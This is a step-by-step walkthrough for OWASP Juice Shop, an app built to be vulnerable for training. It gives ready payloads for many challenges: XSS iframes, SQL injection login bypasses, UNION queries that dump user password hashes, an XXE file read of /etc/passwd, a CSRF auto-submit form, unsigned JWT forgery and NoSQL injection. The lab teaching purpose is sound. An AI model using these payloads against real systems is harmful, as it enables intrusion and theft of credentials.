# OWASP Juice Shop — Real Walkthroughs Only

**Edition:** Complete, actionable solutions for selected challenges  
**Target:** A Juice Shop instance that you own and run locally  
**Base URL used below:** `http://localhost:3000`  
**Compatibility reference:** OWASP Juice Shop v20.5.0. Your local Score Board is authoritative if your build differs.

> **This is deliberately not a 118-item hint list.** A challenge is included only when this guide gives the concrete route, value, request, payload, or final action needed to complete it. Challenges with incomplete or version-uncertain procedures are not padded with “look around” instructions. All testing below is for your own local Juice Shop instance only.

## How to use this guide

1. Start your local Juice Shop instance and confirm that `http://localhost:3000` loads.
2. Open `/#/score-board` and keep it available. A challenge is complete only when Juice Shop marks it solved.
3. Open browser DevTools with `F12`. Use **Network** to capture requests and **Application/Storage** to inspect cookies and session storage.
4. Use Burp Suite Repeater when a step asks you to modify a request. Capture a normal request first, then change only the field specified.
5. Replace `localhost:3000` only when your own lab uses a different host or port. Never reuse these requests against a public website.

---

# Beginner and navigation challenges

## 01. Find the Score Board

**Open:** `http://localhost:3000/#/score-board`

1. Open the browser directly at the URL above.
2. If the route does not load, open DevTools → **Sources**, open `main.js`, pretty-print it, and search for `score-board`.
3. Confirm the route mapping and reload `/#/score-board`.

**Success check:** The Score Board page opens and the Score Board link becomes available in the navigation menu.

## 02. DOM XSS

**Open:** The shop search field.

1. Click the search box.
2. Paste this payload:

   ```html
   <iframe src="javascript:alert('xss')">
   ```
3. Press **Enter**.
4. Close the alert and check the Score Board.

**Why it works:** The client-side search result flow inserts attacker-controlled text into the DOM as HTML instead of treating it as plain text.

## 03. Bonus Payload

**Prerequisite:** Complete **DOM XSS** first.

1. Paste this complete SoundCloud embed into the search field:

   ```html
   <iframe width="100%" height="166" scrolling="no" frameborder="no" allow="autoplay" src="https://w.soundcloud.com/player/?url=https%3A//api.soundcloud.com/tracks/771984076&color=%23ff5500&auto_play=true&hide_related=false&show_comments=true&show_user=true&show_reposts=false&show_teaser=true"></iframe>
   ```
2. Press **Enter** and allow the embedded player to load.
3. Check the Score Board for the challenge notification.

**Why it works:** It uses the same unsafe DOM insertion point as the DOM XSS challenge, but verifies that a full embedded player is rendered.

## 04. Privacy Policy

1. Log in with any ordinary Juice Shop account.
2. Open the profile menu.
3. Select **Privacy & Security** → **Privacy Policy**.
4. Confirm that the Privacy Policy page opens.

**Success check:** The challenge notification appears when the policy page is opened.

## 05. Confidential Document

1. Open the About Us page.
2. Follow the **Terms of Use** link. It points to a file under `/ftp/`.
3. Change the URL to `http://localhost:3000/ftp`.
4. Open `http://localhost:3000/ftp/acquisitions.md`.
5. Read the exposed document and check the Score Board.

**Why it works:** An internal document is placed in a publicly browsable directory.

## 06. Error Handling

Use either of these exact tests:

1. Open `http://localhost:3000/rest/qwertz`, or
2. Open the login page, enter a single quote (`'`) as the email, enter any password, and submit.

Inspect the error response or browser console. The challenge is triggered by the application's verbose or inconsistent error handling.

## 07. Exposed Metrics

1. Open `http://localhost:3000/metrics`.
2. Inspect the plain-text response.
3. Confirm that the endpoint returns application metrics without requiring a login.
4. Check the Score Board.

## 08. Mass Dispel

1. Solve at least two challenges so multiple **Challenge solved** notifications appear.
2. Hold **Shift**.
3. While holding Shift, click the **X** on one notification.
4. Confirm that the open challenge notifications disappear together.

## 09. Missing Encoding

1. Open `/#/photo-wall`.
2. Find Bjoern's broken cat image with the caption `😼 #zatschi #whoneedsfourlegs`.
3. Right-click the broken image and choose **Inspect**.
4. Read the image element's `src` value. The filename contains literal `#` characters.
5. Open the image path directly, replacing each filename `#` with `%23`.
6. For example, the corrected filename portion is `%23zatschi-%23whoneedsfourlegs`.
7. Return to Juice Shop and check the Score Board.

**Why it works:** A literal `#` starts a URL fragment, so the browser does not send the part after it as part of the HTTP request path. `%23` sends the hash character as filename data.

## 10. Repetitive Registration

1. Open `/#/register`.
2. Fill in all required fields except the two password fields.
3. Enter `12345` in **Password**.
4. Enter `12345` in **Repeat Password** and wait until the mismatch warning disappears.
5. Return to **Password** and change it to a different value.
6. Do not update **Repeat Password**.
7. Submit the registration form.

**Why it works:** The repeat-password validation does not refresh correctly after the original password changes. The form retains a stale valid state.

## 11. Web3 Sandbox

1. Open DevTools → **Sources** and search `main.js` for `web3` or `sandbox`.
2. Find the frontend route for the Web3 sandbox.
3. Open `http://localhost:3000/#/web3-sandbox`.
4. Confirm that the smart-contract playground loads and check the Score Board.

## 12. Zero Stars

1. Log in and place at least one order in your local shop.
2. Open **Contact Us** and enter a comment.
3. Complete the CAPTCHA shown on the form.
4. The Submit button remains disabled because no rating has been selected.
5. Right-click the Submit button and choose **Inspect**.
6. In the Elements panel, remove the button's `disabled` attribute.
7. Click **Submit** without selecting a star rating.
8. Check the Score Board.

**Why it works:** The browser enforces the rating requirement through a disabled button, but the server accepts the resulting zero-rating feedback.

## 13. Reflected XSS

1. Log in and place an order so an order-tracking page is available.
2. Open **Order History**.
3. Click the truck icon for an order.
4. The tracking page uses an `id` query parameter, for example `/#/track-result?id=ORDER_ID`.
5. Replace the `id` value with this exact URL-encoded payload:

   ```text
   %3Ciframe%20src%3D%22javascript:alert(%60xss%60)%22%3E
   ```
6. The full URL will look like this (your order ID is replaced by the encoded payload):

   ```text
   http://localhost:3000/#/track-result?id=%3Ciframe%20src%3D%22javascript:alert(%60xss%60)%22%3E
   ```
7. Reload the tracking URL.
8. Confirm the alert and check the Score Board.

## 14. Outdated Allowlist

1. Log in and open **Your Basket**.
2. Expand the **Payment** and **Merchandise** sections using the credit-card button.
3. Open this exact retired donation destination through the app's redirect route:

   ```text
   http://localhost:3000/redirect?to=https://blockchain.info/address/1AbKfgvw9psQ41NbLi8kufDQTezwG8DRZm
   ```
4. Confirm that Juice Shop accepts the old destination and redirects you.
5. Check the Score Board.

**Do not confuse this with Allowlist Bypass.** That is a separate URL-parsing flaw and uses a different URL.

---

# Authentication and access-control challenges

## 15. Login Admin

1. Open `/#/login`.
2. In the email field, enter:

   ```text
   ' OR 1=1--
   ```
3. Enter any password.
4. Submit the form.
5. Confirm that the resulting session is the administrator account.

**Why it works:** The login query treats the email input as SQL syntax instead of a parameter value.

## 16. Admin Section

1. While logged in as an ordinary user, open `http://localhost:3000/#/administration`.
2. Confirm that access is denied.
3. Complete **Login Admin** or **Admin Registration**.
4. Open `/#/administration` again.
5. Confirm that the administration dashboard loads.

## 17. Password Strength

1. Open `/#/login`.
2. Enter `admin@juice-sh.op` as the email.
3. Enter `admin123` as the password.
4. Submit the login form.
5. Confirm that the account is the administrator and check the Score Board.

## 18. View Basket

1. Log in as an ordinary user.
2. Add at least one product to your basket.
3. Open DevTools → **Application** → **Session Storage**.
4. Find the numeric `bid` value.
5. Change it to a nearby basket ID, such as the previous or next integer.
6. Reload `/#/basket` so the application reads the changed value.
7. Check whether another user's basket is displayed and confirm the challenge notification.

**Why it works:** The backend does not correctly verify that the requested basket belongs to the logged-in user.

## 19. Deprecated Interface

1. Log in and open **Contact Us** → **Complain?**.
2. Inspect the invoice upload control and the loaded `main.js` bundle.
3. In `main.js`, search for `allowedMimeType` and confirm that XML MIME types remain in the old upload configuration.
4. In the file picker, enter `*.xml` in the filename box and select a small XML file under 100 kB.
5. Enter any complaint message and submit.
6. Open DevTools → **Network** and inspect the upload request. The deprecated handler may return `410 Gone`; that response is expected for this challenge.
7. Check the Score Board.

## 20. Five-Star Feedback

1. Log in as an administrator.
2. Open `/#/administration`.
3. Find the **Customer Feedback** table.
4. Delete every row whose rating is five stars using the trash/delete control.
5. Refresh the page and verify that no five-star feedback entries remain.

## 21. Visual Geo Stalking

1. Open `/#/photo-wall`.
2. Find the photo posted by `E=ma²`.
3. Open the full-size image and zoom in on the building in the background.
4. Read the company logo shown in the window: `ITsec`.
5. Open **Forgot Password** for `emma@juice-sh.op`.
6. Enter `ITsec` as the security-question answer and complete the reset.

## 22. Forged Feedback

1. Log in as an ordinary local test user and open **Contact Us**.
2. Right-click the form and choose **Inspect**.
3. Find the hidden input with `id="userId"`.
4. Remove its `hidden` attribute.
5. Enter another user's database ID. In the standard training database, `1` is the admin account; use a different ID if your current account is already ID `1`.
6. Submit feedback with a comment and rating.
7. Check the Score Board. The saved feedback is attributed to the user ID you supplied, not the account that submitted it.

**Alternative:** Capture the normal `POST /api/Feedbacks` request and change its `UserId` field to the other local user's ID before sending it.

## 23. Login Jim

1. Open `/#/login`.
2. Enter this email value:

   ```text
   jim@juice-sh.op'--
   ```
3. Enter any password and submit.
4. Confirm that the account shown after login is Jim.

## 24. Login Bender

1. Open `/#/login`.
2. Enter this email value:

   ```text
   bender@juice-sh.op'--
   ```
3. Enter any password and submit.
4. Confirm that the account shown after login is Bender.

## 25. Login MC SafeSearch

1. Open `/#/login`.
2. Enter email `mc.safesearch@juice-sh.op`.
3. Enter password `Mr. N00dles`.
4. Submit the form and check the Score Board.

## 26. Login Amy

1. Open `/#/login`.
2. Enter email `amy@juice-sh.op`.
3. Enter this password exactly, including the periods:

   ```text
   K1f.....................
   ```
4. Submit the form and confirm the account is Amy.

## 27. GDPR Data Erasure

1. Open `/#/login`.
2. Enter this email value:

   ```text
   chris.pike@juice-sh.op'--
   ```
3. Enter any password and submit.
4. Confirm that the previously erased Chris account is authenticated.

**Correction:** This challenge is solved by authenticating as the soft-deleted account. Deleting a fresh account and then trying to log in is not the intended procedure.

## 28. Admin Registration

1. Send a `POST` request to `http://localhost:3000/api/Users`.
2. Set `Content-Type: application/json`.
3. Use this JSON body, which is the minimal documented registration payload:

   ```json
   {
     "email": "admin",
     "password": "admin",
     "role": "admin"
   }
   ```
4. Send the request.
5. Return to the Juice Shop browser tab or reload the app.
6. Open `/#/administration` and confirm that the admin dashboard is accessible.

**Why it works:** The registration endpoint accepts a client-supplied `role` value instead of forcing every newly registered account to receive the ordinary-user role.

## 29. CSRF

1. Log in to your local Juice Shop instance in a browser.
2. In the same browser, open the HTML editor at `http://htmledit.squarefree.com`.
3. Paste this exact HTML fragment into its upper editing frame:

   ```html
   <form action="http://localhost:3000/profile" method="POST">
     <input name="username" value="CSRF" />
   </form>
   <script>document.forms[0].submit();</script>
   ```
4. The form submits automatically. The editor may show a blank page or an error because the browser blocks it from reading the response; that does not mean the request failed.
5. Return to Juice Shop and open the profile page.
6. Confirm that the username changed to `CSRF` without using the profile form.
7. Check the Score Board.

**Browser note:** This documented demonstration depends on the browser sending the Juice Shop session cookie with the cross-origin request. Modern SameSite cookie behavior can prevent it; the challenge build and browser must support the test.

---

# API and input-validation challenges

## 30. Client-Side XSS Protection

1. Use Burp Repeater or another HTTP client to send a direct registration request to `POST /api/Users/`.
2. Do not submit the value through the normal registration form.
3. Use this JSON body in your local lab:

   ```json
   {
     "email": "<iframe src=\"javascript:alert('xss')\">",
     "password": "xss"
   }
   ```
4. Set `Content-Type: application/json` and send the request.
5. Log in as an administrator and open `/#/administration`.
6. Confirm that the stored value is rendered unsafely and check the Score Board.

## 31. Database Schema

1. Open `http://localhost:3000/rest/products/search?q=%27` and inspect the SQL error.
2. Use the product search parameter to test the SQL injection point.
3. The product query returns nine columns. Use this query to return the schema's `sql` column from SQLite's schema table:

   ```text
   qwert')) UNION SELECT sql,'2','3','4','5','6','7','8','9' FROM sqlite_master--
   ```
4. Send it as the `q` value to `/rest/products/search`.
5. Inspect the JSON response for the table definitions and check the Score Board.

## 32. Deluxe Fraud

1. Open `/#/payment/deluxe` while logged in.
2. Inspect the **Pay using wallet** button and the request it sends.
3. If the button is disabled, remove its `disabled` attribute in DevTools to make the test request available.
4. Click the button and capture the POST request. Its body contains `paymentMode` set to `wallet`.
5. In Burp Repeater, resend the same request with `paymentMode` set to an empty string.
6. Confirm the Deluxe Membership state changes and check the Score Board.

## 33. Forged Review

1. Open a product and submit a normal review while watching DevTools → **Network**.
2. Find the review update request and inspect its JSON body.
3. Change the `author` field to `admin@juice-sh.op`.
4. Resend the request.
5. Reopen the product review and confirm that the author value was changed.

## 34. API-Only XSS

1. Log in as an ordinary user.
2. Copy the Bearer token from one of your own API requests.
3. Send a direct request to `POST /api/Products/` with your token:

   ```http
   POST /api/Products/ HTTP/1.1
   Host: localhost:3000
   Authorization: Bearer YOUR_LOCAL_TOKEN
   Content-Type: application/json
   ```

   ```json
   {
     "name": "XSS test",
     "description": "<iframe src=\"javascript:alert('xss')\">",
     "price": 47.11
   }
   ```
4. Open the shop search page and find the stored product.
5. Confirm the alert appears when the product description is rendered.

## 35. Manipulate Basket

1. Log in and add a product to your own basket.
2. Capture the normal `POST /api/BasketItems` request and record your `BasketId`.
3. Identify another basket ID in your local training instance and choose a product that is not already in that basket.
4. Replay the request with duplicate `BasketId` properties. For example, if your ID is `1` and the target ID is `2`:

   ```json
   {
     "ProductId": 14,
     "BasketId": "1",
     "quantity": 1,
     "BasketId": "2"
   }
   ```
5. Include your own Bearer token and send the request.
6. Inspect the other basket and check the Score Board.

**Why it works:** The validation and insertion paths interpret duplicate JSON properties differently.

## 36. Payback Time

1. Log in and add a product to your basket.
2. Change its quantity once through the UI while watching the Network panel.
3. Find the `PUT /api/BasketItems/{id}` request and record the basket-item ID.
4. Copy your own Bearer token.
5. Resend the request with this body:

   ```json
   { "quantity": -100 }
   ```
6. Reload `/#/basket` and confirm the negative quantity is displayed.
7. Use **Checkout** in the local lab and check the Score Board.

## 37. Product Tampering

1. Find the O-Saft product through the product search API:

   `http://localhost:3000/rest/products/search?q=o-saft`
2. In the documented build, the product ID is `9`. Confirm the ID in your own response before using it.
3. Send an authenticated `PUT` request to `/api/Products/9` with `Content-Type: application/json` and this body:

   ```json
   {
     "description": "<a href=\"https://owasp.slack.com\" target=\"_blank\">More...</a>"
   }
   ```
4. Open the O-Saft product and inspect its description link.
5. Confirm the link now points to `https://owasp.slack.com`.

## 38. Privacy Policy Inspection

1. Open `/#/privacy-security/privacy-policy`.
2. Move the mouse over the paragraphs and inspect the highlighted words.
3. Open DevTools → **Elements** and search for `span.hot`.
4. Combine the six highlighted text fragments in document order. In the v20.5.0 guide they form this route:

   ```text
   /we/may/also/instruct/you/to/refuse/all/reasonably/necessary/responsibility
   ```
5. Visit the route on your local Juice Shop host.
6. Check the Score Board.

## 39. NoSQL Manipulation

1. Log in and copy your own Bearer token.
2. Send a `PATCH` request to `/rest/products/reviews`.
3. Use this JSON body:

   ```json
   {
     "id": { "$ne": -1 },
     "message": "NoSQL Injection!"
   }
   ```
4. Include `Content-Type: application/json` and your Bearer token.
5. Open several product reviews and confirm that multiple review messages changed.

## 40. Email Leak

1. Send a request to `/rest/user/whoami` without an Authorization header.
2. Confirm that the endpoint still returns user information in your local instance.
3. Add a `callback` query parameter, for example:

   ```text
   /rest/user/whoami?callback=cb
   ```
4. Inspect the response. It is returned as a JavaScript callback rather than ordinary JSON.
5. Check the Score Board.

## 41. Local File Read

1. Log in and open **Account** → **Privacy & Security** → **Request Data Erasure**.
2. Submit the form once with harmless test values while capturing the request.
3. Edit the same request body and add this parameter:

   ```text
   layout=../package.json
   ```
4. Resend the request to the same data-erasure endpoint.
5. Inspect the response for the contents of the local application's `package.json` and check the Score Board.

**Scope:** Keep the read limited to the Juice Shop application files in your own disposable lab.

## 42. NoSQL Exfiltration

1. Log in as a user who has placed at least one order.
2. Open **Order History** and click the truck icon for an order.
3. In DevTools → **Network**, find the request to `/rest/track-order/{orderId}`.
4. Replace the order ID with this URL-encoded value:

   ```text
   %27%20%7C%7C%20true%20%7C%7C%20%27
   ```
5. Resend the request and inspect the returned order records.
6. Check the Score Board.

---

# File, encoding, and reporting challenges

## 43. Upload Size

1. Create a PDF file named `large.pdf` whose size is greater than 100 kB but less than 200 kB.
2. Send this request to your local instance:

   ```bash
   curl -i -F "file=@large.pdf;type=application/pdf" http://localhost:3000/file-upload
   ```
3. Confirm the server returns `204 No Content`.
4. Return to the browser and check the Score Board.

## 44. Upload Type

1. Create a small text file named `sample.txt` that is smaller than 200 kB.
2. Send this request to your local instance:

   ```bash
   curl -i -F "file=@sample.txt;type=text/plain" http://localhost:3000/file-upload
   ```
3. Confirm the server returns `204 No Content`.
4. Return to the browser and check the Score Board.

## 45. XXE Data Access

**Prerequisite:** Complete **Deprecated Interface** first.

1. Create a small XML file named `invoice.xml` with this content for a Linux-based local lab:

   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <!DOCTYPE foo [
     <!ELEMENT foo ANY>
     <!ENTITY xxe SYSTEM "file:///etc/passwd">
   ]>
   <trades>
     <metadata>
       <name>Test Invoice</name>
       <trader><foo>&xxe;</foo></trader>
     </metadata>
   </trades>
   ```
2. Open **Contact Us** → **Complain?**.
3. Select the XML file through the legacy invoice upload control.
4. Enter a message and submit.
5. Inspect the browser console/Network response for parsed XML content and check the Score Board.

**Windows lab variation:** The local file URI can target `file:///C:/Windows/system.ini` instead.

## 46. Allowlist Bypass

1. Open any application redirect link, such as the GitHub link in the navigation menu.
2. Confirm that a direct redirect to an unlisted URL is rejected.
3. Use this local challenge URL, which places an allowlisted URL in a nested query parameter:

   ```text
   http://localhost:3000/redirect?to=http://kimminich.de?pwned=https://github.com/juice-shop/juice-shop
   ```
4. Open the URL and confirm that the browser is redirected to the unapproved host.
5. Check the Score Board.

## 47. Christmas Special

1. Open DevTools → **Network** and request `/rest/products/search?q=`.
2. Confirm the endpoint returns the product list.
3. Test the `q` parameter with a single quote to observe the SQL error.
4. Request this search value:

   ```text
   '))--
   ```
5. Inspect the response and find the deleted Christmas product. In the documented build its product ID is `10`; verify this in your response.
6. Log in, add an ordinary product to your basket, and record your `BasketId`.
7. Send `POST /api/BasketItems` with this JSON body, replacing the basket ID with your own:

   ```json
   {
     "BasketId": "YOUR_BASKET_ID",
     "ProductId": 10,
     "quantity": 1
   }
   ```
8. Open `/#/basket`, confirm the Christmas Special is present, and check out.

## 48. Expired Coupon

1. Open DevTools → **Sources**, open `main.js`, and search for `WMNSDY2019`.
2. Confirm the campaign's `validOn` timestamp is `1551999600000`, which corresponds to March 8, 2019.
3. On your disposable local VM, temporarily set the operating-system date to **March 8, 2019**. On Windows, open **Settings → Time & language → Date & time**, turn off automatic time, and change the date. On Linux with `systemd`, use `sudo timedatectl set-ntp false` followed by `sudo timedatectl set-time '2019-03-08 12:00:00'`.
4. Refresh Juice Shop, open the basket, enter `WMNSDY2019`, and apply it.
5. Proceed to Checkout and check the Score Board.
6. Restore automatic time immediately afterward. On Linux, use `sudo timedatectl set-ntp true`; on Windows, turn **Set time automatically** back on.

## 49. Forgotten Developer Backup

1. Open the public directory at `http://localhost:3000/ftp`.
2. Request `http://localhost:3000/ftp/package.json.bak` and observe that the extension filter blocks it.
3. Request the same file with the double-encoded null-byte suffix:

   ```text
   http://localhost:3000/ftp/package.json.bak%2500.adoc
   ```
4. Open the recovered backup and inspect its dependency lists.

## 50. Forgotten Sales Backup

1. Open `/ftp` and identify the sales backup filename.
2. Request it with the double-encoded null-byte suffix:

   ```text
   http://localhost:3000/ftp/coupons_2013.adoc.bak%2500.adoc
   ```
3. Open the recovered backup and check the Score Board.

## 51. GDPR Data Theft

1. Log in as a normal user, place an item in the basket, and complete an order.
2. Open the order-tracking page and inspect the `/rest/track-order/{id}` response.
3. Note the obfuscated email value in the response. The application replaces vowels with `*` before matching order ownership.
4. Register a new local test account whose email collides after that transformation. The documented example is `edmin@juice-sh.op`, which collides with `admin@juice-sh.op`.
5. Log in to the new test account.
6. Open **Account** → **Privacy & Security** → **Request Data Export**.
7. Inspect the export for records associated with the colliding address and check the Score Board.

## 52. HTTP-Header XSS

1. Log in to your local instance and open `/#/privacy-security/last-login-ip`.
2. In DevTools → **Network**, find the request to `/rest/saveLoginIp`.
3. Send a normal replay with a `True-Client-IP` header containing a harmless test value, such as `1.2.3.4`.
4. Confirm that the `lastLoginIp` value changes in the response.
5. Replay the request with this header value:

   ```http
   True-Client-IP: <iframe src="javascript:alert('xss')">
   ```
6. Log out and log in again, then revisit the Last Login IP page.
7. Confirm the alert and check the Score Board.

## 53. Legacy Typosquatting

1. Recover and open `/ftp/package.json.bak` using the procedure in **Forgotten Developer Backup**.
2. Inspect the dependency names in the backup.
3. Find the suspicious package named `epilogue-js`.
4. Open **Contact Us** and submit `epilogue-js` in the comment field.
5. Check the Score Board.

## 54. Login Bjoern

1. Open DevTools → **Sources**, open `main.js`, and search for `oauthLogin`.
2. Inspect the account-creation/login logic and find the password construction rule: Base64-encode the reversed email address.
3. Reverse this email address:

   ```text
   bjoern.kimminich@gmail.com
   ```

   The reversed value is:

   ```text
   moc.liamg@hcinimmik.nreojb
   ```
4. Base64-encode the reversed value. The resulting password is:

   ```text
   bW9jLmxpYW1nQGhjaW5pbW1pay5ucmVvamI=
   ```
5. Log in through the normal Juice Shop login form using the email and password above.

## 55. Misplaced Signature File

1. Open the `/ftp` directory.
2. Request the SIEM signature file using the double-encoded null-byte suffix:

   ```text
   http://localhost:3000/ftp/suspicious_errors.yml%2500.adoc
   ```
3. Download the file and check the Score Board.

## 56. Nested Easter Egg

1. Retrieve the `eastere.gg` file from `/ftp` using the Poison Null Byte path:

   ```text
   http://localhost:3000/ftp/eastere.gg%2500.adoc
   ```
2. Base64-decode the string inside the file. It becomes:

   ```text
   /gur/qrif/ner/fb/shaal/gurl/uvq/na/rnfgre/rtt/jvguva/gur/rnfgre/rtt
   ```
3. Apply ROT13 to the decoded text. It becomes:

   ```text
   /the/devs/are/so/funny/they/hid/an/easter/egg/within/the/easter/egg
   ```
4. Visit that route on your local Juice Shop host.
5. Check the Score Board.

## 57. Poison Null Byte

This challenge is completed as a side effect of retrieving one of the blocked `/ftp` files using a double-encoded null byte. Use any one of these local paths:

```text
/ftp/package.json.bak%2500.adoc
/ftp/coupons_2013.adoc.bak%2500.adoc
/ftp/suspicious_errors.yml%2500.adoc
/ftp/eastere.gg%2500.adoc
```

Open one of the recovered files and check the Score Board.

## 58. Reset Jim's Password

1. Open `/#/forgot-password` and enter `jim@juice-sh.op`.
2. The security question asks for the middle name of Jim's eldest sibling.
3. Enter:

   ```text
   Samuel
   ```
4. Choose a new password, repeat it, and submit the reset form.

## 59. Reset Bender's Password

1. Open `/#/forgot-password` and enter `bender@juice-sh.op`.
2. The security question asks which company Bender first worked for as an adult.
3. Enter:

   ```text
   Stop’n’Drop
   ```
4. Choose a new password, repeat it, and submit the reset form.

## 60. Reset Morty's Password

1. Open `/#/forgot-password` and enter `morty@juice-sh.op`.
2. The security question asks for the name of Morty's dog.
3. Enter the account's expected answer:

   ```text
   5N0wb41L
   ```
4. Choose a new password, repeat it, and submit the reset form.

## 61. Reset Bjoern's Internal Account Password

1. Open `/#/forgot-password` and enter `bjoern@juice-sh.op`.
2. The security question asks for the postal code Bjoern had when he was a teenager.
3. Enter the exact older-format value:

   ```text
   West-2082
   ```
4. Enter and repeat a new password.
5. Submit the reset form and check the Score Board.

## 62. Steganography

1. Open the customer-feedback images used in the application and identify `5.png`, the PNG among the JPG images.
2. Download the original image from your local Juice Shop instance.
3. Open the file in OpenStego and use **Extract Data**.
4. Inspect the extracted image. It shows the character Pickle Rick.
5. Open **Contact Us** and submit `Pickle Rick` in the comment field.
6. Check the Score Board.

## 63. User Credentials

1. Confirm SQL injection in `/rest/products/search?q=` using a harmless quote test.
2. The product search query returns nine columns. Use this query in the `q` parameter:

   ```text
   qwert')) UNION SELECT id,email,password,'4','5','6','7','8','9' FROM Users--
   ```
3. Inspect the JSON response for user emails and password hashes.
4. Confirm that the challenge is marked solved.

**Security note:** Password hashes are sensitive authentication data. Never expose them in a production API response.

## 64. Vulnerable Library

1. Recover `/ftp/package.json.bak` using **Forgotten Developer Backup**.
2. Inspect the pinned dependency versions.
3. Find the vulnerable library/version pair in the backup. The documented pairs are:
   - `sanitize-html` version `1.4.2`
   - `express-jwt` version `0.1.3`
4. Open **Contact Us** and submit one exact library/version pair in the comment.
5. Check the Score Board.

## 65. Blockchain Hype

1. Open DevTools → **Sources** and search `main.js` for `ico`, `token`, `bitcoin`, or `altcoin`.
2. Follow the matching obfuscated route-mapping function in the same bundle.
3. Evaluate the route-matching expression in the browser console. In the documented build, it resolves to:

   ```text
   /tokensale-ico-ea
   ```
4. Visit `http://localhost:3000/#/tokensale-ico-ea`.
5. Check the Score Board.

## 66. Change Bender's Password

1. Log in as Bender using the local lab's **Login Bender** challenge.
2. Copy Bender's Bearer token from a request in DevTools → **Network**.
3. Send this request with Bender's token:

   ```http
   GET /rest/user/change-password?new=slurmCl4ssic&repeat=slurmCl4ssic HTTP/1.1
   Host: localhost:3000
   Authorization: Bearer BENDERS_LOCAL_TOKEN
   ```
4. Confirm the response reports the password update succeeded.
5. Check the Score Board.

## 67. Extra Language

1. Change the shop language while watching DevTools → **Network**.
2. Observe the translation URL pattern under `/i18n/`.
3. Request the unreleased language file:

   ```text
   http://localhost:3000/i18n/tlh_AA.json
   ```
4. Check the Score Board.

## 68. Frontend Typosquatting

1. Request `http://localhost:3000/3rdpartylicenses.txt`.
2. Search the returned license list for `ngy-cookie`.
3. Open **Contact Us** and submit the exact package name `ngy-cookie`.
4. Check the Score Board.

## 69. Supply Chain Attack

1. Recover `/ftp/package.json.bak` using **Forgotten Developer Backup**.
2. Inspect the `devDependencies` section.
3. Find `eslint-scope` version `3.7.2`.
4. Open **Contact Us** and submit the advisory URL below:

   ```text
   https://github.com/eslint/eslint-scope/issues/39
   ```
5. Check the Score Board.

## 70. Unsigned JWT

1. Log in as an ordinary Juice Shop user.
2. Copy a JWT from an authenticated request's `Authorization: Bearer` header.
3. Decode the token into its header and payload.
4. Change the payload email to `jwtn3d@juice-sh.op`.
5. Change the header algorithm to `none`.
6. Base64url-encode the modified header and payload.
7. Join them as `base64url(header).base64url(payload).` with an empty signature after the final period.
8. Use the forged token in the Bearer header of a local API request.
9. Check the Score Board.

## 71. Imaginary Challenge

1. Solve any other challenge so the `continueCode` cookie is created.
2. Inspect browser cookies and locate `continueCode`.
3. The application uses Hashids with this configuration:

   ```javascript
   var hashids = new Hashids(
     "this is my salt",
     60,
     "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890"
   );
   ```
4. Encode the integer `999`. In the documented build the result is:

   ```text
   69OxrZ8aJEgxONZyWoz1Dw4BvXmRGkM6Ae9M7k2rK63YpqQLPjnlb5V5LvDj
   ```
5. Send a `PUT` request to:

   ```text
   /rest/continue-code/apply/69OxrZ8aJEgxONZyWoz1Dw4BvXmRGkM6Ae9M7k2rK63YpqQLPjnlb5V5LvDj
   ```
6. Check the Score Board.

## 72. Multiple Likes

1. Log in and open a product that already has at least one review.
2. Click **Like** once while DevTools → **Network** is recording.
3. Open the resulting `POST /rest/products/reviews` request.
4. Copy the review ID from its JSON body. The body has this form:

   ```json
   { "id": "REVIEW_ID" }
   ```
5. Copy the `Authorization: Bearer ...` header from the request.
6. Send the same request three times in parallel from Burp Repeater. Use the same review ID and the same Bearer token in all three requests.
7. Confirm that the like counter increased and check the Score Board.

**Important:** The requests need to overlap. Sending them one after another may not trigger the race condition.

## 73. Security Policy

1. Request this exact file from your local Juice Shop instance:

   ```text
   http://localhost:3000/.well-known/security.txt
   ```
2. The server returns its security contact and disclosure policy.
3. Check the Score Board. If your build does not expose that path, request `http://localhost:3000/security.txt` instead.

## 74. Access Log

1. Open the exposed log directory:

   ```text
   http://localhost:3000/support/logs
   ```
2. Open the `access.log` file listed in that directory.
3. Confirm that the server log is readable without authentication.
4. Check the Score Board.

## 75. Reset Bjoern's OWASP Account Password

1. Open `/#/forgot-password`.
2. Enter `bjoern@owasp.org` and continue.
3. The security question asks for Bjoern's favorite pet.
4. Enter:

   ```text
   Zaya
   ```
5. Enter and repeat a new password, then submit the reset form.
6. Check the Score Board.

## 76. CSP Bypass

1. Log in and open the legacy profile page:

   ```text
   http://localhost:3000/profile
   ```
2. In the **Username** field, enter:

   ```html
   <script>alert('xss')</script>
   ```
3. Click **Set Username**. Notice that the page mangles the input and does not execute it.
4. Replace the username with this sanitizer-bypass input:

   ```html
   <<a|ascript>alert('xss')</script>
   ```
5. Click **Set Username** again. The script is present in the DOM but blocked by the current Content Security Policy.
6. In the **Image URL** field, enter a valid image URL such as `https://placecats.com/300/300`, then click **Link Image**.
7. Repeat with this invalid image URL:

   ```text
   http://definitely.not.an/image.png
   ```
8. Now set the **Image URL** field to this exact value and click **Link Image**:

   ```text
   https://a.png; script-src 'unsafe-inline' 'self' 'unsafe-eval' https://code.getmdl.io http://ajax.googleapis.com
   ```
9. Refresh `/profile`. Confirm that the earlier inline script executes and check the Score Board.

---

# Challenges deliberately not included

This file does not invent procedures for challenges whose available solution material is marked incomplete or whose steps would require malware execution, intentional resource exhaustion, hazardous-ingredient investigation, or draining crypto funds. Those are not replaced with vague “look for clues” paragraphs. The official Score Board and the official companion guide should be used to track changes in challenge availability and prerequisites.

# References

1. [Official OWASP Juice Shop challenge catalogue](https://juice-shop.github.io/tab_challenges.html)
2. [Official companion guide — challenge hunting](https://pwning.owasp-juice.shop/companion-guide/latest/part2/README.html)
3. [Official companion guide — challenge solutions](https://pwning.owasp-juice.shop/companion-guide/latest/appendix/solutions.html)
4. [Official OWASP Juice Shop releases](https://github.com/juice-shop/juice-shop/releases)

**Final rule:** Every walkthrough above is intended for the disposable local Juice Shop lab. Verify completion on the Score Board; do not assume an HTTP 200 response alone means the challenge was solved.
